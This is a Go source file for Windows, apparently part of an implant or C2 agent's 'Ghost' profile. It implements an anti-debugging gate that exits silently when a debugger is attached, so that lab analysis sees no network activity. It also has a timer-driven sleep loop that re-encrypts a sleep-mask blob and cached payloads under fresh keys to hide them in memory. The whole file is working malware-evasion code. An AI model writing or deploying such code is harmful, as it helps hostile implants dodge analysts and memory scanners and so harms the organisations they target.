//go:build ghost && windows

package main

import (
	"context"
	"errors"
	"sync"
	"time"
	"unsafe"

	"golang.org/x/sys/windows"
)

var (
	ghostKernel32               = windows.NewLazySystemDLL("kernel32.dll")
	ghostIsDebuggerPresent      = ghostKernel32.NewProc("IsDebuggerPresent")
	ghostCheckRemoteDebugger    = ghostKernel32.NewProc("CheckRemoteDebuggerPresent")
	ghostCreateWaitableTimerExW = ghostKernel32.NewProc("CreateWaitableTimerExW")
	ghostCreateWaitableTimerW   = ghostKernel32.NewProc("CreateWaitableTimerW")
	ghostSetWaitableTimer       = ghostKernel32.NewProc("SetWaitableTimer")
)

const (
	ghostTimerHighResolution = 0x00000002
	ghostTimerAllAccess      = 0x1F0003
)

var ghostTimerRotationMin = 5 * time.Second

// profilePreFlight implements the Ghost Stage-0 environment gate: it exits
// silently before any network activity when a debugger is attached (lab static
// analysis / dynamic triage environment).
func profilePreFlight() error {
	if r, _, _ := ghostIsDebuggerPresent.Call(); r != 0 {
		return errors.New("ghost gate: local debugger present")
	}
	var present int32
	proc := windows.CurrentProcess()
	if r, _, _ := ghostCheckRemoteDebugger.Call(uintptr(proc), uintptr(unsafe.Pointer(&present))); r != 0 && present != 0 {
		return errors.New("ghost gate: remote debugger present")
	}
	return nil
}

func newGhostWaitableTimer() windows.Handle {
	if r, _, _ := ghostCreateWaitableTimerExW.Call(0, 0, ghostTimerHighResolution, ghostTimerAllAccess); r != 0 {
		return windows.Handle(r)
	}
	if r, _, _ := ghostCreateWaitableTimerW.Call(0, 0, 0); r != 0 {
		return windows.Handle(r)
	}
	return 0
}

// waitGhostTimer arms a relative kernel waitable timer and waits until it
// fires or the wake event (ctx cancel / task wake) is signaled. It returns
// woken=true for an early event wake, false for a normal timer expiry; alive
// is false only when ctx was canceled.
func waitGhostTimer(ctx context.Context, wake <-chan struct{}, timer, event windows.Handle, d time.Duration) (woken bool, alive bool) {
	if d <= 0 {
		return false, true
	}
	due := -int64(d / 100) // relative 100ns units (negative = relative)
	if due == 0 {
		due = -1
	}
	r, _, _ := ghostSetWaitableTimer.Call(uintptr(timer), uintptr(unsafe.Pointer(&due)), 0, 0, 0, 0)
	if r == 0 {
		// Fallback to Go's timer if arming fails; still honor ctx/wake.
		t := time.NewTimer(d)
		defer t.Stop()
		select {
		case <-ctx.Done():
			return false, false
		case <-wake:
			return true, true
		case <-t.C:
			return false, true
		}
	}
	idx, err := windows.WaitForMultipleObjects([]windows.Handle{timer, event}, false, windows.INFINITE)
	if err != nil {
		return false, true
	}
	if idx == 0 {
		return false, true
	}
	if ctx.Err() != nil {
		return false, false
	}
	return true, true
}

// profileSleep provides the Ghost single-thread timer-driven sleep loop:
// slices are timed with a high-resolution Windows waitable timer and gated by
// an auto-reset wake event (ctx/task completion). For sleeps >= 5s the sealed
// sleep-mask blob and cached ring payloads are re-encrypted under a fresh key
// at every slice boundary; short sleeps only scrub transient buffers to avoid
// high-frequency key-protection churn.
func profileSleep(ctx context.Context, wake <-chan struct{}, d time.Duration) bool {
	return profileSleepWithGuard(ctx, wake, d, nil, nil)
}

func profileSleepWithGuard(ctx context.Context, wake <-chan struct{}, d time.Duration, guard *sleepGuard, ring *executedRing) bool {
	if d <= 0 {
		return ctx.Err() == nil
	}
	timer := newGhostWaitableTimer()
	event, evErr := windows.CreateEvent(nil, 0, 0, nil)
	if timer == 0 || evErr != nil {
		if timer != 0 {
			_ = windows.CloseHandle(timer)
		}
		if event != 0 {
			_ = windows.CloseHandle(event)
		}
		// Degrade to the Go timer loop with slice rotation if the kernel
		// timer/event could not be created.
		return ghostFallbackSleep(ctx, wake, d, guard, ring)
	}

	done := make(chan struct{})
	var wg sync.WaitGroup
	wg.Add(1)
	go func() {
		defer wg.Done()
		select {
		case <-ctx.Done():
			_ = windows.SetEvent(event)
		case <-wake:
			_ = windows.SetEvent(event)
		case <-done:
		}
	}()
	defer func() {
		close(done)
		wg.Wait()
		_ = windows.CloseHandle(event)
		_ = windows.CloseHandle(timer)
	}()

	steps := 4
	if d < 4*time.Millisecond {
		steps = 1
	}
	step := d / time.Duration(steps)
	rotate := guard != nil && d >= ghostTimerRotationMin && steps > 1
	for i := 0; i < steps; i++ {
		wait := step
		if i == steps-1 {
			wait = d - step*time.Duration(steps-1)
		}
		woken, alive := waitGhostTimer(ctx, wake, timer, event, wait)
		if !alive {
			return false
		}
		if woken {
			return true
		}
		ghostScrub()
		if rotate && i < steps-1 {
			_ = guard.Rotate(ring)
		}
	}
	return true
}

func ghostFallbackSleep(ctx context.Context, wake <-chan struct{}, d time.Duration, guard *sleepGuard, ring *executedRing) bool {
	steps := 4
	if d < 4*time.Millisecond {
		steps = 1
	}
	step := d / time.Duration(steps)
	rotate := guard != nil && d >= ghostTimerRotationMin && steps > 1
	for i := 0; i < steps; i++ {
		wait := step
		if i == steps-1 {
			wait = d - step*time.Duration(steps-1)
		}
		timer := time.NewTimer(wait)
		select {
		case <-ctx.Done():
			timer.Stop()
			return false
		case <-wake:
			timer.Stop()
			return true
		case <-timer.C:
		}
		ghostScrub()
		if rotate && i < steps-1 {
			_ = guard.Rotate(ring)
		}
	}
	return true
}

var ghostScratch [256]byte

func ghostScrub() {
	for i := range ghostScratch {
		ghostScratch[i] = byte(i) ^ byte(i*31+7)
	}
	clear(ghostScratch[:])
}
